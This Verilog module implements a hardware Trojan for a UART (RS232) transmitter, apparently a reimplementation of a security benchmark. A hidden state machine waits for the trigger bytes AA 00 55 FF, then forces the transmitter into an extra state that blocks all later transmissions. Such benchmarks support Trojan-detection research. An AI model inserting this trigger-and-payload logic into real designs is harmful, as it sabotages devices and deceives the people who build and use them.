// RS232-T901 Trojan (transmitter): a state machine clocked by xmitH looks for the byte sequence AA 00 55 FF.
// Once seen, the transmitter FSM is diverted from x_START into the extra state x_DataSend (3'b111), where it
// stays while the Trojan is active and drives the line with DataSend (0): every later transmission is blocked.
// The FSM modification is moved into this module as an override of the host's next_state / xmitDataSelH /
// countEnaH (u_xmit.v), which reproduces the benchmark's x_START and x_DataSend branches exactly.
module Trojan (input sys_clk, sys_rst_l, xmitH, input [7:0] xmit_dataH, input xmit_doneInH,
               input [2:0] state, ns_i, input [1:0] sel_i, input cnt_en_i, uart_i,
               output [7:0] load_data_o, output done_d_o, output [2:0] ns_o, output [1:0] sel_o,
               output cnt_en_o, uart_o);
`include "inc.h"
  localparam B1 = 8'haa, B2 = 8'h00, B3 = 8'h55, B4 = 8'hff;
  reg       DataSend_ena;
  reg [2:0] state_DataSend;
  always @(negedge sys_rst_l or posedge xmitH)
    if (~sys_rst_l) state_DataSend <= s_idle;
    else case (state_DataSend)
      s_idle:   state_DataSend <= (xmit_dataH == B1) ? s_count1 : s_idle;
      s_count1: state_DataSend <= (xmit_dataH == B2) ? s_count2 : s_idle;
      s_count2: state_DataSend <= (xmit_dataH == B3) ? s_count3 : s_idle;
      s_count3: state_DataSend <= (xmit_dataH == B4) ? s_stop   : s_idle;
      s_stop:   state_DataSend <= (xmit_dataH == 8'h11) ? s_idle : s_stop;
      default:  state_DataSend <= state_DataSend;
    endcase
  always @(posedge sys_clk or negedge sys_rst_l)
    if (~sys_rst_l) DataSend_ena <= 1'b0;
    else if (state_DataSend == s_stop) DataSend_ena <= 1'b1;
  wire in_ds  = (state == x_DataSend);
  wire divert = DataSend_ena & ((state == x_START) | in_ds);
  assign ns_o     = divert ? x_DataSend : (in_ds ? x_IDLE : ns_i);
  assign sel_o    = divert ? x_miDataSend : sel_i;
  assign cnt_en_o = divert ? 1'b0 : cnt_en_i;
  assign load_data_o = xmit_dataH;
  assign done_d_o    = xmit_doneInH;
  assign uart_o = (sel_o == x_miDataSend) ? DataSend : uart_i;
endmodule
